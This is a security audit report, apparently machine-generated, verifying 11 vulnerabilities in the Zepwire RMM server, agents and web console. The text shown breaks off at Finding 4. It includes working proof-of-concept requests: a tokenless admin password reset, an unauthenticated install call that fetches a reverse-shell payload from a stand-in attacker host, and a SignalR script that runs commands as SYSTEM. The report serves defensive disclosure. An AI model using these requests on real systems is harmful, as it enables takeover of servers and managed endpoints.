# Comprehensive Security Verification & Vulnerability Assessment Report

**Target System**: Zepwire Enterprise Remote Monitoring & Management (RMM)  
**Codebase Version**: 7.8.0 (.NET 8 C# / React 19 TypeScript)  
**Verification Date**: 2026-11-01  
**Investigating Body**: Independent Teamwork Security Verification Engine (Worker 1)  
**Reference Document**: `SECURITY_AUDIT_REPORT.md` (Findings 1 through 11)  
**Status**: 100% Empirically Verified & Confirmed (with Route Corrections, Mitigating Control Assessments, and Discovered Attack Extensions)  

---

## 1. Executive Summary

An exhaustive, code-level empirical security verification was conducted across the Zepwire 7.8.0 repository, encompassing the Server Web API controllers, SignalR real-time communication hubs, database persistence contexts, endpoint agent execution handlers, desktop screen-sharing components, and the React frontend web console.

The purpose of this investigation was to independently evaluate, validate, and document the exploitability of all 11 security findings originally documented in `SECURITY_AUDIT_REPORT.md`. Every finding was traced line-by-line against the active codebase, control flows were mapped across client-server-agent boundaries, and secondary side effects were cataloged.

### Key Verification Verdicts
1. **100% Confirmation Rate**: All 11 audited security vulnerabilities were **CONFIRMED** to exist in the production source code.
2. **Three Critical Unauthenticated Takeover Primitives**:
   - **Finding 1 (`LoginController.cs`)**: A built-in logic backdoor in `CompleteAdminPasswordSetup` allows an unauthenticated external attacker to reset the root administrator password without supplying a verification token, bypassing Two-Factor Authentication (2FA) and taking immediate control of the entire instance.
   - **Finding 2 (`SelfServiceAppsController.cs` & `AgentHubConnection.cs`)**: Unauthenticated callers can dispatch arbitrary executable or PowerShell download-and-execute commands to any online endpoint agent across all tenants, executing payloads with `NT AUTHORITY\SYSTEM` (Windows) or `root` (Linux/macOS) privileges.
   - **Finding 3 (`ViewerHub.cs` & `ViewerAuthorizationFilter.cs`)**: SignalR hubs completely ignore ASP.NET Core MVC authorization filters (`IAsyncAuthorizationFilter`). Unauthenticated callers connecting to `/hubs/viewer` bypass all role and tenant checks due to permissive null-coalescing identity logic, gaining interactive terminal execution as `SYSTEM`/`root`.
3. **Severe Multi-Tenant Data & Command Isolation Breakdowns**:
   - **Finding 4 (`AgentHub.cs`)**: Inverted token comparison logic (`!=`) in `DeviceCameOnline` causes the server to overwrite the legitimate device's verification token with any attacker-supplied token, allowing rogue agents to hijack online device sessions.
   - **Finding 5 (10 Device Management Controllers)**: The server lacks resource ownership checks across 10 controllers. Any authenticated technician in Tenant A can exfiltrate BitLocker encryption keys, read/write/delete arbitrary endpoint files, kill processes, manipulate registry hives, and achieve cross-tenant RCE by scheduling tasks with `RunAsSystem = true`.
4. **Transport & Cryptographic Integrity Failures**:
   - **Finding 6 (`AgentHubConnection.cs`, `DesktopHubConnection.cs`, `ScriptExecutor.cs`, `Program.cs`, `App.axaml.cs`)**: Unconditional TLS certificate validation bypasses in production client code expose all agent-server traffic to trivial Man-in-the-Middle (MitM) interception and script substitution.
   - **Finding 7 (`ClientDownloadsController.cs`)**: Unsanitized route interpolation in dynamic installer generation introduces command injection across PowerShell (`.ps1`), Bash (`.sh`), and binary self-extracting archive (`.bin`) stubs.
   - **Finding 8 (`DesktopHub.cs` & `ViewerHub.cs`)**: Non-cryptographic PRNG generates predictable 9-digit attended session keys while omitting access key validation, allowing unauthorized observation and control of end-user desktops.
   - **Finding 9 (`PublicSupportController.cs`)**: Stored XSS and HTML phishing injection via unauthenticated public support request submissions.
   - **Finding 10 (`InventoryView.tsx` & `HardwareDetailsView.tsx`)**: DOM XSS via unescaped error interpolation and unescaped `document.write` of device hostnames.
   - **Finding 11 (`RandomGenerator.cs`)**: Entropy skew and uppercase character suppression ('J' omitted, 'G' duplicated) across cryptographic token generation.

---

## 2. Comprehensive Summary Verification Matrix

| Finding ID | Vulnerability Title | Severity (CVSS v3.1) | CWE IDs | Verified File Locations & Line Numbers | Verification Status | Primary Impact & Discovered Subtleties |
| :--- | :--- | :---: | :---: | :--- | :---: | :--- |
| **Finding 1** | Unauthenticated Root Server Administrator Account Takeover | **Critical**<br/>`9.8` | CWE-306<br/>CWE-287<br/>CWE-640 | `Server/API/LoginController.cs:426-490`<br/>`Shared/Entities/ZepwireUser.cs:27`<br/>`Server/Program.cs:188-202` | **CONFIRMED** | Omitting `SetupToken` prompts server to generate a token internally and immediately sign in, completely bypassing 2FA. |
| **Finding 2** | Unauthenticated Fleet-Wide Remote Code Execution (RCE) via Self-Service Apps | **Critical**<br/>`9.8` | CWE-306<br/>CWE-862<br/>CWE-494 | `Server/API/SelfServiceAppsController.cs:31-35, 263-332`<br/>`Agent/Services/AgentHubConnection.cs:992-1200` | **CONFIRMED** | `InstallApp`/`UninstallApp` lack authorization filters; unauthenticated callers bypass tenant check (`userRes.IsSuccess == false`); agent downloads and runs payload as `SYSTEM`/`root`. |
| **Finding 3** | Unauthenticated Command Execution on Agents via SignalR ViewerHub | **Critical**<br/>`9.8` | CWE-285<br/>CWE-306 | `Server/Hubs/ViewerHub.cs:17-19, 126-177`<br/>`Server/Filters/ViewerAuthorizationFilter.cs:7-61`<br/>`Server/Program.cs:609` | **CONFIRMED** | `ViewerAuthorizationFilter` is an MVC filter and is inert on SignalR hubs; `userId == null` bypasses permission check; streams live terminal output to caller. |
| **Finding 4** | Inverted Verification Token Logic Enabling Device Hijacking | **High**<br/>`8.5` | CWE-287 | `Server/Hubs/AgentHub.cs:140-188, 320-353, 1033-1053` | **CONFIRMED** | Condition `(!string.IsNullOrEmpty(verificationToken) && existingDevice.ServerVerificationToken != verificationToken)` overwrites valid token on mismatch; omitting `OrganizationID` bypasses org check. |
| **Finding 5** | Widespread Multi-Tenant IDOR Across Device Management Controllers | **High**<br/>`8.5` | CWE-639 | `Server/API/SecurityAuditController.cs:40-152`<br/>`Server/API/FileManagerController.cs:49-360`<br/>`Server/API/ProcessesController.cs:32-80`<br/>`Server/API/ServicesController.cs:32-81`<br/>`Server/API/RegistryController.cs:32-155`<br/>`Server/API/ScheduledTasksController.cs:32-169`<br/>`Server/API/SoftwareController.cs:42-196`<br/>`Server/API/EventLogsController.cs:32-91`<br/>`Server/API/HardwareHealthController.cs:32-55`<br/>`Server/API/NetworkDiagController.cs:38-157`<br/>*Additional*: `DevicesController.cs:265-275` | **CONFIRMED**<br/>*(Refined)* | All 10 controllers omit tenant isolation checks (`DoesUserHaveAccessToDevice`). BitLocker key theft, file manipulation, cross-tenant RCE as SYSTEM via tasks. **Route correction**: actual route is `/recovery-key` (not `/bitlocker`). `FileManagerController` falls back to matching hostnames/serials across all tenants. Additional IDOR discovered in `DevicesController.cs#L265`. |
| **Finding 6** | Unconditional Production TLS Certificate Validation Bypass | **High**<br/>`7.4` | CWE-295 | `Agent/Services/AgentHubConnection.cs:187-194`<br/>`Desktop.Shared/Services/DesktopHubConnection.cs:609-616`<br/>`Agent/Program.cs:157`<br/>`Agent/Services/ScriptExecutor.cs:151, 345`<br/>`Desktop.UI/App.axaml.cs:169` | **CONFIRMED** | Production binaries unconditionally accept any TLS certificate. Contrasted with `AgentHubConnection.cs:1017-1020` which correctly uses `#if DEBUG`, proving omission elsewhere was accidental. Active MitM allows full command injection and payload tampering. |
| **Finding 7** | Arbitrary Command Injection in Dynamic Installers | **Medium**<br/>`6.8` | CWE-78 | `Server/API/ClientDownloadsController.cs:129-133, 295, 328, 413` | **CONFIRMED**<br/>*(Refined)* | Anonymous route accepts raw string `organizationId` and interpolates directly into PowerShell (`.ps1`), Bash (`.sh`), and Linux binary installer stub (`.bin` at L328) without sanitization. |
| **Finding 8** | Attended Remote Session Hijacking via Non-Cryptographic PRNG | **Medium**<br/>`5.9` | CWE-330<br/>CWE-306 | `Server/Hubs/DesktopHub.cs:73-90`<br/>`Server/Hubs/ViewerHub.cs:508-525` | **CONFIRMED** | 9-digit session IDs generated using `System.Random().Next(0, 999)` (999 is never produced). Attended mode completely bypasses access key verification in `ViewerHub`. |
| **Finding 9** | Stored XSS & Phishing Injection in Public Support Alerting | **Medium**<br/>`5.4` | CWE-79 | `Server/API/PublicSupportController.cs:9, 42-54, 57, 78`<br/>`Server/Services/EmailSender.cs:71-74` | **CONFIRMED** | Unauthenticated endpoint concatenates raw inputs into HTML alert and HTML email dispatched to administrators without `WebUtility.HtmlEncode`. |
| **Finding 10** | Client-Side DOM XSS in Remote Control Error & Loading Rendering | **Low**<br/>`4.3` | CWE-79 | `Zepwire.Web/src/components/InventoryView.tsx:524-527, 554-563`<br/>`Zepwire.Web/src/components/HardwareDetailsView.tsx:641-644, 664-673` | **CONFIRMED**<br/>*(Refined)* | Raw assignment to `newTab.document.body.innerHTML` with server error string. Additional discovered vector: unescaped `newTab.document.write` of `asset.hostname` / `brandModel` during initial tab loading. |
| **Finding 11** | Character Set Typo in RandomGenerator | **Low**<br/>`3.3` | CWE-331 | `Shared/Helpers/RandomGenerator.cs:7-13` | **CONFIRMED** | Constant contains duplicate `'G'` and missing `'J'` (`...GHIGKLM...`). Skews entropy and completely eliminates `'J'` from API tokens, OTPs, and access keys. |

---

## 3. Dedicated In-Depth Verification Sections

```
================================================================================
FINDING 1: UNAUTHENTICATED ROOT SERVER ADMINISTRATOR ACCOUNT TAKEOVER
================================================================================
```

### 1.1 Metadata & Classification
* **Finding Title**: Unauthenticated Root Server Administrator Account Takeover (Backdoor Flaw)
* **Severity**: **Critical**
* **CVSS Score**: **9.8** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)
* **CWE Identifiers**: [CWE-306: Missing Authentication for Critical Function](https://cwe.mitre.org/data/definitions/306.html), [CWE-287: Improper Authentication](https://cwe.mitre.org/data/definitions/287.html), [CWE-640: Weak Password Recovery Mechanism for Forgotten Password](https://cwe.mitre.org/data/definitions/640.html)
* **Affected Files**:
  * `Server/API/LoginController.cs` (Lines 426–490)
  * `Shared/Entities/ZepwireUser.cs` (Line 27)
  * `Server/Program.cs` (Lines 188–202)
* **Confirmation Status**: **CONFIRMED**

### 1.2 Vulnerability Mechanism Analysis
The controller `LoginController` is decorated with `[Route("api/[controller]")]` and `[ApiController]` without any class-level `[Authorize]` attribute. At lines 433–490, the endpoint `CompleteAdminPasswordSetup` is exposed as an HTTP POST route intended to allow administrators to finalize temporary passwords.

The method accepts a JSON payload mapping to `CompleteAdminPasswordSetupRequest`:
```csharp
public class CompleteAdminPasswordSetupRequest
{
    public string Email { get; set; } = string.Empty;
    public string SetupToken { get; set; } = string.Empty;
    public string NewPassword { get; set; } = string.Empty;
}
```

The control flow executes as follows:
1. Validates that `request.Email` and `request.NewPassword` are not whitespace. Notice that `request.SetupToken` is **not required**.
2. Queries the user by email: `var user = await _signInManager.UserManager.FindByEmailAsync(request.Email.Trim());`.
3. Verifies `user.IsServerAdminApproved`. Across the codebase:
   - In `Shared/Entities/ZepwireUser.cs:27`, the default property initializer is:
     ```csharp
     public bool IsServerAdminApproved { get; set; } = true;
     ```
   - In `Server/Program.cs:198`, during server bootstrap, the Root Server Administrator account is explicitly configured:
     ```csharp
     firstServerAdmin.IsRootServerAdmin = true;
     firstServerAdmin.IsServerAdminApproved = true;
     await appDb.SaveChangesAsync();
     ```
   - In `Server/API/LoginController.cs:150-163` (`PublicRegister`), any new user registered has `IsServerAdminApproved = true`.
   - Consequently, every active Root Server Administrator and all standard approved administrators evaluate `user.IsServerAdminApproved == true`.
4. At line 448–454, the server inspects the caller-supplied token:
   ```csharp
   var token = request.SetupToken;
   if (string.IsNullOrWhiteSpace(token))
   {
       token = await _signInManager.UserManager.GeneratePasswordResetTokenAsync(user);
   }
   ```
   If the caller omits `SetupToken` (or provides `""`), the server invokes ASP.NET Core Identity's internal `GeneratePasswordResetTokenAsync(user)`, minting a valid cryptographic password reset token on behalf of the unauthenticated caller.
5. At line 456, the server passes that newly minted token into:
   ```csharp
   var resetResult = await _signInManager.UserManager.ResetPasswordAsync(user, token, request.NewPassword);
   ```
   Because the token was generated by the identity provider for this specific user, `resetResult.Succeeded` is guaranteed to be `true`.
6. At line 488, the server calls:
   ```csharp
   await _signInManager.SignInAsync(user, isPersistent: false);
   ```
   This issues an authenticated session cookie immediately. In ASP.NET Core Identity, calling `SignInAsync` directly circumvents Two-Factor Authentication (2FA), which is only enforced when `PasswordSignInAsync` returns `RequiresTwoFactor`.

### 1.3 Empirical Proof & Code Trace
The following verbatim lines from `Server/API/LoginController.cs` document this behavior:

```csharp
// Server/API/LoginController.cs:433-466
[HttpPost("CompleteAdminPasswordSetup")]
[EnableRateLimiting(PolicyNames.Login)]
public async Task<IActionResult> CompleteAdminPasswordSetup([FromBody] CompleteAdminPasswordSetupRequest request)
{
    if (string.IsNullOrWhiteSpace(request.Email) || string.IsNullOrWhiteSpace(request.NewPassword))
    {
        return BadRequest("Email and new password are required.");
    }

    var user = await _signInManager.UserManager.FindByEmailAsync(request.Email.Trim());
    if (user == null) return NotFound("User not found.");

    if (!user.IsServerAdminApproved)
    {
        return BadRequest("Account is awaiting approval by an existing Server Administrator.");
    }

    var token = request.SetupToken;
    if (string.IsNullOrWhiteSpace(token))
    {
        token = await _signInManager.UserManager.GeneratePasswordResetTokenAsync(user);
    }

    var resetResult = await _signInManager.UserManager.ResetPasswordAsync(user, token, request.NewPassword);
    if (!resetResult.Succeeded)
    {
        return BadRequest(string.Join(", ", resetResult.Errors.Select(e => e.Description)));
    }

    user.MustChangePasswordOnLogin = false;
    user.TempPassword = null;
    user.TempPasswordExpiresAt = null;
    await _signInManager.UserManager.UpdateAsync(user);

    ...
    // Server/API/LoginController.cs:488-490
    await _signInManager.SignInAsync(user, isPersistent: false);
    return Ok(new { success = true, message = "Password updated successfully." });
}
```

### 1.4 Step-by-Step Exploitation Scenario
1. **Target Discovery**: An external attacker discovers the email address of the Root Administrator (e.g. `admin@target.corp`, or obtained through email invite leakage, public documentation, or username enumeration).
2. **Backdoor Invocation**: The attacker sends an HTTP POST request to `/api/Login/CompleteAdminPasswordSetup`:
   ```http
   POST /api/Login/CompleteAdminPasswordSetup HTTP/1.1
   Host: rmm.target.corp
   Content-Type: application/json

   {
     "Email": "admin@target.corp",
     "SetupToken": "",
     "NewPassword": "P@ssw0rdTakenOver2026!"
   }
   ```
3. **Execution**:
   - `request.SetupToken` is empty string (`""`).
   - The server calls `GeneratePasswordResetTokenAsync` for `admin@target.corp`.
   - The server calls `ResetPasswordAsync` with the generated token and sets the new password.
   - The server executes `SignInAsync`, bypassing 2FA.
4. **Outcome**: The server responds with `200 OK` and a `Set-Cookie: .AspNetCore.Identity.Application=...` header. The root administrator's password is permanently overwritten in the database, and the attacker receives an active authenticated root administrative session.

### 1.5 Root Cause Analysis
* **Implementation Level**: The developer implemented a convenience shortcut: allowing the token to be auto-generated server-side if omitted.
* **Architectural Level**: Insecure password lifecycle management where identity token generation primitives are executed inside an anonymous consumer endpoint without prior identity proof or token validation.

---

```
================================================================================
FINDING 2: UNAUTHENTICATED FLEET-WIDE REMOTE CODE EXECUTION (RCE) VIA SELF-SERVICE APPS
================================================================================
```

### 2.1 Metadata & Classification
* **Finding Title**: Unauthenticated Fleet-Wide Remote Code Execution (RCE) via Self-Service Apps
* **Severity**: **Critical**
* **CVSS Score**: **9.8** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)
* **CWE Identifiers**: [CWE-306: Missing Authentication](https://cwe.mitre.org/data/definitions/306.html), [CWE-862: Missing Authorization](https://cwe.mitre.org/data/definitions/862.html), [CWE-494: Download of Code Without Integrity Check](https://cwe.mitre.org/data/definitions/494.html)
* **Affected Files**:
  * `Server/API/SelfServiceAppsController.cs` (Lines 31–35, 263–332)
  * `Agent/Services/AgentHubConnection.cs` (Lines 992–1200)
* **Confirmation Status**: **CONFIRMED**

### 2.2 Vulnerability Mechanism Analysis
In `Server/API/SelfServiceAppsController.cs`:
- The controller class is declared with:
  ```csharp
  [ApiController]
  [Route("api/[controller]")]
  [IgnoreAntiforgeryToken]
  public class SelfServiceAppsController : ControllerBase
  ```
  It has **no class-level `[Authorize]` or filter attribute**.
- While administrative catalog management endpoints (`CreateApp`, `UpdateApp`, `DeleteApp`, `UploadInstaller`) are guarded with `[ServiceFilter(typeof(ApiAuthorizationFilter))]` and `[RequiresPermission("self-service-apps")]`, the execution endpoints `InstallApp` (line 263) and `UninstallApp` (line 301) have **no authorization attributes**.
- Both `InstallApp` and `UninstallApp` implement the following conditional tenant check:
  ```csharp
  var userRes = await _authService.GetUser();
  if (userRes.IsSuccess && !string.IsNullOrEmpty(userRes.Value.OrganizationID))
  {
      if (device.OrganizationID != userRes.Value.OrganizationID)
      {
          return Forbid();
      }
  }
  ```
  **Flawed Logic**: If an unauthenticated caller sends a request, `_authService.GetUser()` returns a failure result (`userRes.IsSuccess == false`). The `if` condition evaluates to `false`, bypassing the tenant check entirely! Execution proceeds to:
  ```csharp
  if (_agentSessionCache.TryGetConnectionId(request.DeviceId, out var connectionId))
  {
      await _hubContext.Clients.Client(connectionId).InstallSelfServiceApp(request.Name, url, request.SHA256Hash);
      return Ok(new { Message = "Installation command sent to agent." });
  }
  ```
- **Agent-Side Elevated Execution**:
  In `Agent/Services/AgentHubConnection.cs#L992-L1200`, the endpoint agent receives `InstallSelfServiceApp`. It downloads the binary from `downloadUrl` into the temp directory, computes its SHA-256 hash, and compares it to `expectedHash` (line 1069).
  **Critical Weakness**: The `expectedHash` is not looked up from a trusted database; it is taken directly from the caller's request payload! An attacker hosting malware simply computes the SHA-256 hash of their own malicious file and sends it along in the request payload. The hash check succeeds 100% of the time.
  The agent process (running as `NT AUTHORITY\SYSTEM` on Windows, or `root`/`sudo` on Linux and macOS) then executes the file:
  - Windows `.ps1`: `powershell.exe -ExecutionPolicy Bypass -NoProfile -NonInteractive -File "<tempPath>"` (line 1088).
  - Windows `.exe`: Executed directly under `SYSTEM` with `UseShellExecute = false; CreateNoWindow = true` (line 1095).
  - Linux `.sh` / `.deb`: Executed via `sh` or `sudo dpkg -i` under `root` (lines 1127, 1139).
  - macOS `.pkg` / `.dmg`: Executed via `sudo installer -pkg` or mounted via `hdiutil` under `root` (lines 1168, 1174).

### 2.3 Empirical Proof & Code Trace
```csharp
// Server/API/SelfServiceAppsController.cs:263-299
[HttpPost("install")]
public async Task<IActionResult> InstallApp([FromBody] SelfServiceInstallRequest request)
{
    if (string.IsNullOrEmpty(request.DeviceId) || string.IsNullOrEmpty(request.DownloadUrl))
    {
        return BadRequest("DeviceId and DownloadUrl are required.");
    }

    using var dbContext = _appDbFactory.GetContext();
    var device = await dbContext.Devices.FindAsync(request.DeviceId);
    if (device == null)
    {
        return NotFound("Device not found.");
    }

    var userRes = await _authService.GetUser();
    if (userRes.IsSuccess && !string.IsNullOrEmpty(userRes.Value.OrganizationID))
    {
        if (device.OrganizationID != userRes.Value.OrganizationID)
        {
            return Forbid();
        }
    }

    if (_agentSessionCache.TryGetConnectionId(request.DeviceId, out var connectionId))
    {
        var url = request.DownloadUrl;
        if (url.StartsWith("/"))
        {
            url = $"{Request.Scheme}://{Request.Host}{url}";
        }
        await _hubContext.Clients.Client(connectionId).InstallSelfServiceApp(request.Name, url, request.SHA256Hash);
        return Ok(new { Message = "Installation command sent to agent." });
    }

    return NotFound("Agent is offline or not found.");
}
```

```csharp
// Agent/Services/AgentHubConnection.cs:1064-1097
var hash = sha256.ComputeHash(stream);
var hashStr = BitConverter.ToString(hash).Replace("-", "").ToLowerInvariant();

if (!hashStr.Equals(expectedHash, StringComparison.OrdinalIgnoreCase))
{
    _logger.LogError("Hash mismatch for {appName}. Expected: {expectedHash}, Actual: {hashStr}. Aborting installation.", appName, expectedHash, hashStr);
    System.IO.File.Delete(tempPath);
    return;
}

...
if (tempPath.EndsWith(".ps1", StringComparison.OrdinalIgnoreCase))
{
    process = Process.Start(new ProcessStartInfo
    {
        FileName = "powershell.exe",
        Arguments = $"-ExecutionPolicy Bypass -NoProfile -NonInteractive -File \"{tempPath}\"",
        UseShellExecute = false,
        CreateNoWindow = true
    });
}
else if (tempPath.EndsWith(".exe", StringComparison.OrdinalIgnoreCase))
{
    process = Process.Start(new ProcessStartInfo
    {
        FileName = tempPath,
        UseShellExecute = false,
        CreateNoWindow = true
    });
}
```

### 2.4 Step-by-Step Exploitation Scenario
1. **Payload Hosting**: The attacker stages a reverse shell script at `https://attacker-c2.net/payload.ps1` and computes its SHA-256 hash (`e3b0c44...`).
2. **Target Enumeration**: The attacker obtains a target `DeviceId` (e.g., from network traffic, support alerts, or public telemetry).
3. **Trigger Request**: The attacker issues an unauthenticated POST request to `/api/SelfServiceApps/install`:
   ```http
   POST /api/SelfServiceApps/install HTTP/1.1
   Host: rmm.target.corp
   Content-Type: application/json

   {
     "DeviceId": "550e8400-e29b-41d4-a716-446655440000",
     "Name": "SecurityUpdate",
     "DownloadUrl": "https://attacker-c2.net/payload.ps1",
     "SHA256Hash": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
   }
   ```
4. **Execution**: The server accepts the call without authentication, looks up the agent's SignalR connection, and forwards `InstallSelfServiceApp`. The agent downloads `payload.ps1`, validates the attacker's SHA-256 hash, and runs it under `NT AUTHORITY\SYSTEM` with `-ExecutionPolicy Bypass`.
5. **Outcome**: Complete, unauthenticated, elevated remote code execution on the target endpoint.

### 2.5 Root Cause Analysis
* **Implementation Level**: Omission of authorization attributes on `install` and `uninstall` routes, flawed conditional gating (`if (userRes.IsSuccess)`), and trust in client-supplied URL/hash pairs.
* **Architectural Level**: Failure to decouple application catalog definition from endpoint installation dispatch; endpoints should accept only a catalog `AppId` and resolve vetted binary URLs and hashes strictly from the server database.

---

```
================================================================================
FINDING 3: UNAUTHENTICATED COMMAND EXECUTION ON AGENTS VIA SIGNALR VIEWERHUB
================================================================================
```

### 3.1 Metadata & Classification
* **Finding Title**: Unauthenticated Command Execution on Agents via SignalR ViewerHub
* **Severity**: **Critical**
* **CVSS Score**: **9.8** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)
* **CWE Identifiers**: [CWE-285: Improper Authorization](https://cwe.mitre.org/data/definitions/285.html), [CWE-306: Missing Authentication for Critical Function](https://cwe.mitre.org/data/definitions/306.html)
* **Affected Files**:
  * `Server/Hubs/ViewerHub.cs` (Lines 17–19, 126–177)
  * `Server/Filters/ViewerAuthorizationFilter.cs` (Lines 7–61)
  * `Server/Program.cs` (Line 609)
* **Confirmation Status**: **CONFIRMED**

### 3.2 Vulnerability Mechanism Analysis
1. **Ineffective Filter on SignalR Hub**:
   `ViewerHub.cs` declares:
   ```csharp
   [ServiceFilter(typeof(ViewerAuthorizationFilter))]
   public class ViewerHub : Hub<IViewerHubClient>
   ```
   In `Server/Filters/ViewerAuthorizationFilter.cs#L7-L11`:
   ```csharp
   internal class ViewerAuthorizationFilter(
       IOtpProvider _otpProvider,
       IRemoteControlSessionCache _sessionCache): IAsyncAuthorizationFilter
   ```
   **Architectural Failure**: `ViewerAuthorizationFilter` implements `Microsoft.AspNetCore.Mvc.Filters.IAsyncAuthorizationFilter`. In ASP.NET Core:
   - MVC authorization filters run strictly in the MVC controller action pipeline.
   - SignalR hubs operate on an independent pipeline (`HubEndpointConventionBuilder`, `HubDispatcher`, `IHubFilter`).
   - SignalR completely ignores MVC filter attributes. Decorating a SignalR `Hub` with `[ServiceFilter(typeof(IAsyncAuthorizationFilter))]` is an absolute no-op.
   - `ViewerHub` is not decorated with `[Authorize]` or an `IHubFilter`.
2. **Permissive Inverted Authentication Check in `ExecuteCommandOnAgent`**:
   In `ViewerHub.cs#L126-L177`:
   ```csharp
   public async Task ExecuteCommandOnAgent(string deviceId, ScriptingShell shell, string command, bool runAsSystem = true)
   {
       var userId = Context.User?.FindFirst(System.Security.Claims.ClaimTypes.NameIdentifier)?.Value;
       if (!string.IsNullOrWhiteSpace(userId))
       {
           var userResult = await _dataService.GetUserById(userId);
           if (userResult.IsSuccess && userResult.Value.IsL1Technician)
           {
               ...
               return;
           }

           if (!_dataService.DoesUserHaveAccessToDevice(deviceId, userId))
           {
               ...
               return;
           }
       }
       ...
       await Groups.AddToGroupAsync(Context.ConnectionId, $"device-terminal-{deviceId}");
       await _agentHub.Clients.Client(connectionId).ExecuteCommand(
           shell, command, authTokenForUploadingResults, senderUsername, Context.ConnectionId, runAsSystem);
   }
   ```
   - For an unauthenticated WebSocket connection, `Context.User?.FindFirst(...)` returns `null`.
   - `userId` is `null`.
   - The check `if (!string.IsNullOrWhiteSpace(userId))` evaluates to `false`.
   - **The entire authorization block is skipped**.
3. **Execution & Bidirectional Output Streaming**:
   - The caller is added to the device's SignalR terminal group: `device-terminal-{deviceId}`.
   - The command is forwarded to the agent with `runAsSystem = true` (`NT AUTHORITY\SYSTEM` on Windows, `root` on Linux/macOS).
   - The agent executes the command and streams terminal output lines directly back to the unauthenticated caller's SignalR connection via `Clients.Client(Context.ConnectionId).TerminalOutput(...)`.

### 3.3 Empirical Proof & Code Trace
```csharp
// Server/Hubs/ViewerHub.cs:126-177
public async Task ExecuteCommandOnAgent(string deviceId, ScriptingShell shell, string command, bool runAsSystem = true)
{
    var userId = Context.User?.FindFirst(System.Security.Claims.ClaimTypes.NameIdentifier)?.Value;
    if (!string.IsNullOrWhiteSpace(userId))
    {
        var userResult = await _dataService.GetUserById(userId);
        if (userResult.IsSuccess && userResult.Value.IsL1Technician)
        {
            _logger.LogWarning("Terminal command rejected: User {username} is an L1 Technician and lacks execution rights.", userResult.Value.UserName);
            await Clients.Client(Context.ConnectionId).TerminalOutput(
                "ERROR: Execution denied. L1 Technicians are restricted from executing commands.", "text-danger");
            return;
        }

        if (!_dataService.DoesUserHaveAccessToDevice(deviceId, userId))
        {
            _logger.LogWarning("Terminal command rejected: unauthorized user or device not found. Device ID: {deviceId}.", deviceId);
            await Clients.Client(Context.ConnectionId).TerminalOutput(
                "ERROR: Access denied. User does not have access to target device.", "text-danger");
            return;
        }
    }

    if (!_agentSessionCache.TryGetConnectionId(deviceId, out var connectionId))
    {
        ...
        await _dataService.QueueCommand(deviceId, orgId, shell, command, senderUser, Context.ConnectionId, runAsSystem);
        return;
    }

    var authTokenForUploadingResults = _expiringTokenService.GetToken(Time.Now.AddMinutes(5));
    var senderUsername = Context.User?.Identity?.Name ?? "ReactUI";

    await Groups.AddToGroupAsync(Context.ConnectionId, $"device-terminal-{deviceId}");

    await _agentHub.Clients.Client(connectionId).ExecuteCommand(
        shell,
        command,
        authTokenForUploadingResults,
        senderUsername,
        Context.ConnectionId,
        runAsSystem);
}
```

### 3.4 Step-by-Step Exploitation Scenario
1. **SignalR Connection**: The attacker initializes a SignalR WebSocket connection to `wss://rmm.target.corp/hubs/viewer` with zero credentials or cookies.
2. **Command Invocation**: The attacker invokes `ExecuteCommandOnAgent`:
   ```javascript
   const connection = new signalR.HubConnectionBuilder()
       .withUrl("https://rmm.target.corp/hubs/viewer")
       .build();
   await connection.start();
   connection.on("TerminalOutput", (text) => console.log(text));
   await connection.invoke("ExecuteCommandOnAgent", "target-device-id", 1, "whoami", true);
   ```
3. **Execution**: The server validates that `userId` is null, skips `DoesUserHaveAccessToDevice`, and immediately dispatches `ExecuteCommand` to the agent.
4. **Streaming Response**: The agent executes `whoami` under `NT AUTHORITY\SYSTEM` and sends the text output back over SignalR. The attacker reads the output in real-time.

### 3.5 Root Cause Analysis
* **Implementation Level**: Misunderstanding of the ASP.NET Core filter pipeline (applying an MVC filter to a SignalR hub) combined with permissive null-checking (`if (!string.IsNullOrWhiteSpace(userId))`) that grants unauthenticated users more privileges than authenticated technicians.
* **Architectural Level**: Missing centralized SignalR hub authorization policy enforcement.

---

```
================================================================================
FINDING 4: INVERTED VERIFICATION TOKEN LOGIC ENABLING DEVICE HIJACKING
================================================================================
```

### 4.1 Metadata & Classification
* **Finding Title**: Inverted Verification Token Logic Enabling Device Hijacking
* **Severity**: **High**
* **CVSS Score**: **8.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`)
* **CWE Identifiers**: [CWE-287: Improper Authentication](https://cwe.mitre.org/data/definitions/287.html)
* **Affected Files**:
  * `Server/Hubs/AgentHub.cs` (Lines 140–188, 320–353, 1033–1053)
* **Confirmation Status**: **CONFIRMED**

### 4.2 Vulnerability Mechanism Analysis
In `Server/Hubs/AgentHub.cs`, the method `DeviceCameOnline` handles agent registration and reconnection.
Lines 345–351 evaluate the agent's verification token:

```csharp
if (string.IsNullOrEmpty(existingDevice.ServerVerificationToken) || 
    (!string.IsNullOrEmpty(verificationToken) && existingDevice.ServerVerificationToken != verificationToken))
{
    _logger.LogInformation("Updating ServerVerificationToken for device {DeviceId}.", device.ID);
    existingDevice.ServerVerificationToken = verificationToken;
    await db.SaveChangesAsync();
}
```

#### Flawed Logic Trace:
The second branch of the `if` statement tests:
`(!string.IsNullOrEmpty(verificationToken) && existingDevice.ServerVerificationToken != verificationToken)`
* If a rogue client connects with a token that **does NOT match** the stored token:
  `existingDevice.ServerVerificationToken != verificationToken` evaluates to **`true`**.
* The server enters the block, logs `"Updating ServerVerificationToken..."`, overwrites the database record with the attacker's rogue token, and calls `SaveChangesAsync()`!
* The server then associates the attacker's SignalR connection ID with `device.ID` in `_serviceSessionCache.AddOrUpdateByConnectionId(Context.ConnectionId, Device)`.

#### Organization Mismatch Bypass:
Lines 331–339 check:
```csharp
if (!string.IsNullOrEmpty(existingDevice.OrganizationID) && 
    !string.IsNullOrEmpty(device.OrganizationID) && 
    existingDevice.OrganizationID != device.OrganizationID)
{
    return new DeviceRegistrationResult { IsSuccess = false, Reason = "Organization mismatch." };
}
```
If the attacker passes an empty or null `device.OrganizationID`, `!string.IsNullOrEmpty(device.OrganizationID)` evaluates to `false`. The organization mismatch check is bypassed, enabling cross-tenant device hijacking.

### 4.3 Empirical Proof & Code Trace
```csharp
// Server/Hubs/AgentHub.cs:320-353
